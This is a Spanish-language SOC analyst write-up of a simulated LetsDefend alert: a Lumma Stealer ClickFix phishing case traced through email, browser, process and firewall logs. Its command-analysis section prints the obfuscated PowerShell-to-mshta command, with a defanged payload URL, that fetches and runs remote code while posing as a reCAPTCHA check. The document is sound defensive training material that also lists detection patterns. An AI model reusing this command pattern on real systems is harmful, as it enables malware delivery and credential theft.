# Triaje SOC: Lumma Stealer vía ClickFix (LetsDefend SOC338)

> Plataforma: LetsDefend (entorno de entrenamiento, datos simulados) · Rol: Analista SOC L1
> Alerta: SOC338 – Lumma Stealer - DLL Side-Loading via Click Fix Phishing · EventID 316 · Severidad: Critical
> Fecha de la alerta: 2025-03-13 09:44 (+03:00) · Fecha de mi análisis: 2026-12-07

## Resumen
Un correo que suplantaba a Windows Update llegó al buzón del usuario Dylan. El usuario abrió el enlace y siguió las instrucciones ClickFix (Win+R → Ctrl+V → Enter). Así ejecutó un PowerShell oculto y ofuscado que lanzó `mshta.exe` para descargar el payload desde `overcoatpassably[.]shop`. El firewall permitió la descarga. Clasificación: **True Positive**. Se contuvo el equipo y se eliminó el correo.

## Resultados

| Etiqueta | Detalle |
|---|---|
| **Hallazgo** | El correo fue entregado (Action: Allowed). Dylan visitó `windows-update[.]site` y 11 s después ejecutó el comando ClickFix. |
| **Verificado** | Cadena `explorer.exe → powershell.exe (oculto, ofuscado) → mshta.exe`. Conexión `172.16.17.216 → 172.67.139.19:443` **permitida** por el firewall, con Request URL del payload y proceso `mshta.exe`. Equipo contenido. |
| **Límite** | No se observó actividad posterior del payload (robo de credenciales o exfiltración) en los logs disponibles. La conexión a `77.88.21.119` (Yandex LLC, 0/92 en VirusTotal, sin eventos en Log Management) no se pudo vincular al malware. |

## Normalización horaria
Email Security y Log Management muestran las horas 6 h por detrás de la alerta y del Endpoint (+03:00). Ejemplos: el correo figura a las 03:44, la alerta a las 09:44 (+03:00), el firewall a las 17:26:20 y el proceso mshta a las 23:26:20. **Toda la línea de tiempo está expresada en +03:00.**

## Línea de tiempo (+03:00)
| Hora | Fuente | Evento |
|---|---|---|
| 2025-03-13 09:44:32 | Exchange (Log Management) | `132.232.40[.]201:23542 → 172.16.20.3:25` (SMTP), entrega del correo al servidor Exchange |
| 23:26:08 | Browser History | Dylan visita `hxxps://windows-update[.]site/` |
| 23:26:19 | Terminal History | PowerShell `-w 1` con comando ofuscado (`'ms]]]ht]]]a]]].]]]exe …' -replace ']'`) |
| 23:26:20 | Processes | `mshta.exe` (PID 7284), padre `powershell.exe` |
| 23:26:20 | Firewall / Network Action | `172.16.17.216:34211 → 172.67.139.19:443`, **allowed**, Request URL `…/maloy.mp4` |
| 23:26:31–32 | Terminal History | Segunda ejecución del comando (el usuario lo pegó dos veces) |
| 23:27:15 | Network Action | Conexión a `77.88.21.119` (Yandex), sin vínculo confirmado |
| — | Endpoint Security | Contención del equipo · eliminación del correo |

## Investigación paso a paso
1. **Correo** (Email Security): remitente `update@windows-update[.]site`, SMTP `132.232.40[.]201`, destinatario `dylan@letsdefend[.]io`, asunto *"Upgrade your system to Windows 11 Pro for FREE"*, sin adjunto. El cuerpo incluye las instrucciones ClickFix, una cuenta regresiva y una plantilla clonada de Microsoft.
2. **Reputación**:
   - IP `132.232.40.201`: etiquetada como Lumma Stealer en Threat Intel (fuente anónima). VirusTotal 2/92 (ESET, Gridinsoft). CN, AS45090 Tencent Cloud. Los comentarios de la comunidad la registran como C2 de Cobalt Strike en 2022 (Sekoia.io). **Lo tomé como contexto y no como atribución**, porque la IP es de infraestructura cloud reasignable.
   - Dominio `windows-update.site`: etiquetado como Lumma Stealer en Threat Intel.
   - Dominio `overcoatpassably.shop`: VirusTotal **12/92** (Kaspersky, Sophos, Fortinet: Malware; BitDefender, G-Data: Phishing).
3. **Interacción del usuario**: Browser History confirma la visita a `windows-update[.]site`. La búsqueda por la IP del correo solo mostró el SMTP entrante, porque la web y el payload se alojan en otra infraestructura.
4. **Ejecución**: Terminal History y el árbol de procesos confirman PowerShell oculto → mshta remoto.
5. **Descarga**: el log de Firewall muestra la conexión permitida con la URL del payload y el proceso `mshta.exe`.
6. **Contención**: equipo `Dylan` (172.16.17.216) aislado. Correo eliminado.

## Análisis del comando
```
PowerShell.exe -w 1 powershell -Command ('ms]]]ht]]]a]]].]]]exe hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4' -replace ']') # ✅ ''I am not a robot - reCAPTCHA Verification ID: 3824''
```
- `-w 1`: ventana oculta.
- `]` intercalados + `-replace ']'`: ofuscación para evadir detecciones que buscan el texto `mshta.exe`.
- `mshta.exe <URL>`: binario legítimo de Windows (LOLBin) que ejecuta HTA/JScript remoto. La extensión `.mp4` es un disfraz.
- `# ✅ I am not a robot…`: comentario que PowerShell ignora. En la caja de Win+R el usuario solo ve esa parte y cree que pegó un "código de verificación".

## IOCs
| Tipo | Valor (defangeado) | Fuente | Veredicto |
|---|---|---|---|
| Remitente | `update@windows-update[.]site` | Email Security | Malicioso |
| IP (SMTP) | `132.232.40[.]201` | Threat Intel, VirusTotal | Malicioso (Lumma) |
| Dominio | `windows-update[.]site` | Threat Intel | Malicioso (Lumma) |
| URL payload | `hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4` | Terminal History, Firewall | Malicioso |
| Dominio | `overcoatpassably[.]shop` | VirusTotal 12/92 | Malicioso |
| IP payload | `172.67.139[.]19` (Cloudflare) | Firewall | Infraestructura del payload |

> No se incluye el hash `15c80b5b…5f03`: corresponde al binario legítimo `C:\Windows\System32\mshta.exe`, no al malware.

## Mapeo MITRE ATT&CK
(Antes de publicar, confirmar los IDs en attack.mitre.org; T1204.004 es una técnica reciente)
| Táctica | Técnica | Evidencia en el caso |
|---|---|---|
| Initial Access | T1566.002 Spearphishing Link | Correo con enlace a `windows-update[.]site` |
| Execution | T1204.004 Malicious Copy and Paste | Instrucciones Win+R → Ctrl+V → Enter |
| Execution | T1059.001 PowerShell | `PowerShell.exe -w 1 … -Command` |
| Defense Evasion | T1027 Obfuscated Files or Information | `'ms]]]ht]]]a…' -replace ']'` |
| Defense Evasion | T1564.003 Hidden Window | `-w 1` |
| Defense Evasion | T1218.005 Mshta | `mshta.exe hxxps://…/maloy.mp4` |
| Command and Control | T1105 Ingress Tool Transfer | Descarga de `maloy.mp4` permitida por el firewall |

**Comparación con el mapeo oficial de LetsDefend:** T1059/.001, T1204/.001, T1574/.002, T1027, T1105.
- Coincidimos en PowerShell, ofuscación y transferencia de herramientas (T1105, que agregué tras la comparación).
- LetsDefend usa T1204.001 (*Malicious Link*); yo agregué T1204.004 (*Malicious Copy and Paste*), más específica para ClickFix.
- T1574.002 (*DLL Side-Loading*) figura en el mapeo oficial y en el nombre de la alerta, pero **no la observé** en la evidencia revisada (Límite).
- Yo agregué T1218.005 y T1564.003, observadas en la línea de comandos.

## Mi aporte documentado
- **Normalicé las zonas horarias** entre fuentes con 6 h de desfase para construir una línea de tiempo coherente.
- **Separé la evidencia del contexto**: el historial de Cobalt Strike de la IP quedó como reputación y no como atribución, y la baja detección (2/92) se explica por tratarse de infraestructura cloud.
- **Correlacioné tres fuentes independientes** (Browser History, procesos y firewall) en el mismo segundo para verificar la descarga, y no solo el intento.
- **Desofusqué el comando** y expliqué cada técnica de evasión.
- **Descarté un falso IOC**: el hash de `mshta.exe`, que es un binario legítimo.

## Recomendaciones / detección
- Restablecer las credenciales de Dylan (sesiones, navegador y cuentas guardadas), porque Lumma roba credenciales y cookies del navegador.
- Bloquear los IOCs en correo, proxy y firewall. Buscar otros destinatarios del mismo remitente.
- Detección: alertar sobre `mshta.exe` con URL `http(s)` en la línea de comandos, o con proceso padre `powershell.exe`.
- Detección: alertar sobre PowerShell lanzado por `explorer.exe` con `-w 1`/`-w hidden` y `-replace`, típico de ClickFix (cambios en la clave RunMRU).
- Concienciación: ninguna verificación legítima pide pegar comandos en Win+R.

## Resultado y alcance
- Clasificación final: **True Positive** (correcta) · Cerrada el 2026-12-07 · SLA 50.32 · Dificultad: Medium

### Respuestas del playbook según la evidencia
| Pregunta | Respuesta correcta | Evidencia |
|---|---|---|
| Parse Email | Enviado 2025-03-13 09:44 (+03:00); SMTP `132.232.40[.]201`; remitente `update@windows-update[.]site`; destinatario `dylan@letsdefend[.]io`; contenido sospechoso; sin adjunto | Email Security |
| Are there attachments or URLs in the email? | **Yes**: URL `hxxps://windows-update[.]site/` | Cuerpo del correo |
| Analyze URL/attachment | **Malicious** | Threat Intel (Lumma Stealer), VirusTotal |
| Check if mail delivered to user | **Delivered** | Device Action: Allowed; log Exchange SMTP entrante |
| Delete email | Correo eliminado del buzón | Email Security |
| Check if someone opened the malicious file/URL | **Opened** | Browser History 23:26:08, Terminal History 23:26:19, Firewall allowed 23:26:20 |
| Containment | Equipo `Dylan` (172.16.17.216) contenido | Endpoint Security |

- Alcance: laboratorio de entrenamiento con datos simulados; sin sistemas reales ni de terceros.

## Evidencia
Extractos saneados en [evidencia.md](evidencia.md). Las capturas originales se conservan fuera del repositorio porque muestran datos del navegador y de la cuenta.
